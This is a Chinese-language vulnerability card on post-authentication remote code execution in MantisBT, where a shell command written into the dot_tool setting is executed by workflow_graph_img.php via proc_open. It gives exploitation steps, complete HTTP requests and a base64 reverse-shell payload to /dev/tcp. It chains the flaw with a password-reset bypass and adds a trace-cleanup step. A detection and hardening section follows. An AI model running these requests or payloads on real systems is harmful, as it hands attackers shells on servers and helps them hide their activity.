---
id: web-php-rce-mantisbt-admconfig-dot-tool-graphviz-command-injection
title: MantisBT 管理员配置注入 RCE：adm_config_set 写入 dot_tool，workflow_graph_img.php 拼入 Graphviz proc_open 执行命令
type: scenario
domain: web
path: web/php/rce
technique: mantisbt-adm-config-dot-tool-proc-open-injection
aliases:
- MantisBT 认证后 RCE
- MantisBT dot_tool 命令注入
- workflow_graph_img.php RCE
- adm_config_set 配置注入
- relationship_graph_enable
- Graphviz proc_open 注入
tags:
- mantisbt
- php
- command-injection
- config-injection
- graphviz
- proc-open
- post-auth
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V811
  verified_at: '2026-11-15T11:10:57+08:00'
  notes: 已对照原文与6张截图核对：adm_config_set.php 经 form_security_validate 后 config_set 写库（图04 config_table 显示 dot_tool=echo <base64> | base64 -d | /bin/bash; 与 relationship_graph_enable=1；图05/06 断点显示 config_set 的 UPDATE/INSERT 参数），workflow_graph_img.php 取 config_get('dot_tool')→new Graph('workflow',...,)→Graph::output 拼接 '->graphviz_tool . " -T" . ' 后 proc_open，与原文代码逐行一致；PoC base64 解码为 bash -i >& /dev/tcp/127.0.0.1/4444 0>&1。原文未给该 RCE 的受影响版本区间（复现 2.2.2），不设 versions；非 CVE，cve 留空。与密码重置卡组成原文完整链；dedup 最高候选为自身，其余 new/related，独立成卡成立。未在本机复现。
---

## 一句话结论

MantisBT 管理员可通过 `adm_config_set.php` 创建/修改全局配置；把 `relationship_graph_enable` 设为 1，再把 `dot_tool` 设为 `echo <base64反弹shell> | base64 -d | /bin/bash;`，随后访问 `workflow_graph_img.php`：该页取 `config_get('dot_tool')` 作为 Graphviz 可执行文件传入 `Graph`，`Graph::output()` 用 `$this->graphviz_tool . ' -T' . $format` 拼接后 `proc_open`，命令分隔符直接导致命令执行，拿到 www-data 反弹 shell。

## 原理

- **配置项是攻击者可控的“可执行程序名”**：`adm_config_set.php` 经 `form_security_validate('adm_config_set')` 校验 CSRF token 后调用 `config_set($f_config_option, $t_value, $f_user_id, $f_project_id)`，把任意 config_option/value 写入数据库（全局 `user_id=0/project_id=0`）；`dot_tool` 的本意是配置 Graphviz 的可执行文件路径。
- **配置值进入 shell 命令**：`workflow_graph_img.php` 中 `$t_dot_tool = config_get('dot_tool')`，传给 `new Graph('workflow', $attrs, $t_dot_tool)`；`Graph::__construct` 把第三个参数保存为 `graphviz_tool`；`Graph::output()` 中：
  `$t_command = $this->graphviz_tool . ' -T' . $p_format;`
  再 `proc_open($t_command, ...)`。由于 `proc_open` 在 shell 语义下执行，`dot_tool` 值中的 `;`、`|`、`$()` 等分隔符可追加任意命令；文章用 `;` 结尾的 base64 解码反弹 shell。
- **前置开关**：先写 `relationship_graph_enable=1` 使工作流图功能生效，`workflow_graph_img.php` 才会走到 Graph 生成逻辑；两个配置都以全局（user_id=0、project_id=0）写入，请求里 `type=0`，由 `config_set` 决定插入或更新。
- **权限语境**：该功能本身要求管理员（`manage_configuration_threshold` 或管理员），不是未授权漏洞；风险在于“管理员=可执行任意命令”加上弱口令/默认口令/认证绕过（如 CVE-2017-7615 密码重置）即构成完整 RCE 链；管理员本可安装插件改代码，但此路径无需写文件、无需重启，可直接命令执行并清理痕迹。
- **清理**：文章 exploit 最后登录管理员会话，经 `adm_config_report.php` 取 `adm_config_delete_token`，对 `dot_tool` 与 `relationship_graph_enable` 调 `adm_config_delete.php` 删除，恢复原状，降低留痕。

## 触发条件

- 已获得管理员（或具备管理配置权限）的 MantisBT 会话；管理员账号可通过弱口令、默认口令或认证绕过获得。
- `workflow_graph_img.php` 可达（默认安装即存在）且 Graphviz 相关功能未被禁用。
- `adm_config_set.php`/`adm_config_report.php` 可用（默认后台功能），CSRF token 可正常从页面提取。
- 目标进程可以执行 shell（`proc_open` 未禁用，PHP 未关闭相关函数）。

## 利用步骤

1. 登录管理员会话（本文链路中先用任意密码重置接管 administrator）。
2. GET `/adm_config_report.php`，从响应提取 `adm_config_set_token`。
3. POST `/adm_config_set.php` 创建 `relationship_graph_enable=1`：
   `adm_config_set_token=<token>&user_id=0&original_user_id=0&project_id=0&original_project_id=0&config_option=relationship_graph_enable&original_config_option=&type=0&value=1&action=create&config_set=Create+Configuration+Option`
4. 重新取 token，POST 创建 `dot_tool=echo <base64> | base64 -d | /bin/bash;`（value 需 URL 编码，base64 内容里的 `+`、`=` 用 `%2B`、`%3D` 或 quote_plus）。
5. GET `/workflow_graph_img.php`，Graph 输出时 `proc_open` 执行拼接命令，攻击机监听端口收到反弹 shell。
6. 清理：删除 `dot_tool` 与 `relationship_graph_enable` 两个配置项。

## PoC

反弹 shell 载荷：

```text
echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xMjcuMC4wLjEvNDQ0NCAwPiYx | base64 -d | /bin/bash;
```

配置写入（两包，第二包 value 为上面的命令，`;` 结尾触发注入）：

```text
POST /mantisbt/adm_config_set.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Cookie: MANTIS_secure_session=1; MANTIS_STRING_COOKIE=...; PHPSESSID=...

adm_config_set_token=<token1>&user_id=0&original_user_id=0&project_id=0&original_project_id=0&config_option=relationship_graph_enable&original_config_option=&type=0&value=1&action=create&config_set=Create+Configuration+Option
```

```text
POST /mantisbt/adm_config_set.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Cookie: MANTIS_secure_session=1; MANTIS_STRING_COOKIE=...; PHPSESSID=...

adm_config_set_token=<token2>&user_id=0&original_user_id=0&project_id=0&original_project_id=0&config_option=dot_tool&original_config_option=&type=0&value=echo+YmFzaCAtaSA%2BJiAvZGV2L3RjcC8xMjcuMC4wLjEvNDQ0NCAwPiYx+%7C+base64+-d+%7C+%2Fbin%2Fbash%3B&action=create&config_set=Create+Configuration+Option
```

触发：

```text
GET /mantisbt/workflow_graph_img.php HTTP/1.1
Cookie: MANTIS_secure_session=1; MANTIS_STRING_COOKIE=...; PHPSESSID=...
```

数据库侧结果：`config_table` 中 `dot_tool` 的 value 即为命令串，`relationship_graph_enable` 为 1。

## 变体与关联

- 前置接管：[[web-generic-auth-mantisbt-cve-2017-7615-empty-confirm-hash-password-reset]]（未授权重置 administrator 密码，与本卡组成完整攻击链）。
- 同类“配置值进命令”模式：配置中心/后台任务把可写配置拼入 system/exec/proc_open 的通用命令注入面（可参考 [[web-php-rce-command-injection-blacklist-base64-tee-webshell]]、[[web-php-rce-cacti-cve-2025-24367-rrdtool-parameter-injection]] 的工具参数注入思路）。
- 边界：目标未启用管理员配置权限、`proc_open` 被 disable_functions、或 `relationship_graph_enable` 被写死关闭/功能移除时，本条不成立；纯管理员场景下应视为“管理员到命令执行”的高权限滥用，而非越权漏洞。

## 检测与防御

- 检测：`adm_config_set.php` 出现 `config_option=dot_tool` 或 `relationship_graph_enable` 的创建/更新，尤其 value 含 `;`、`|`、`&`、`$(`、`base64 -d`、`/dev/tcp`；随后 `workflow_graph_img.php` 请求与异常子进程（dot/graphviz 被替换为 shell）出现；配置表短时间新增后又被删除。
- 防御：限制管理员配置页访问（IP 白名单/二次认证）；对 `dot_tool` 等命令类配置做服务端白名单（只允许预置可执行文件绝对路径，禁止分隔符/元字符）；用 `proc_open` 数组参数形式避免 shell 解析；禁用 `proc_open/exec` 或用 PHP-FPM 加固。
- 加固：消除弱口令/默认 administrator，修复认证绕过入口；监控配置文件与数据库配置表变更；管理员操作审计与告警。
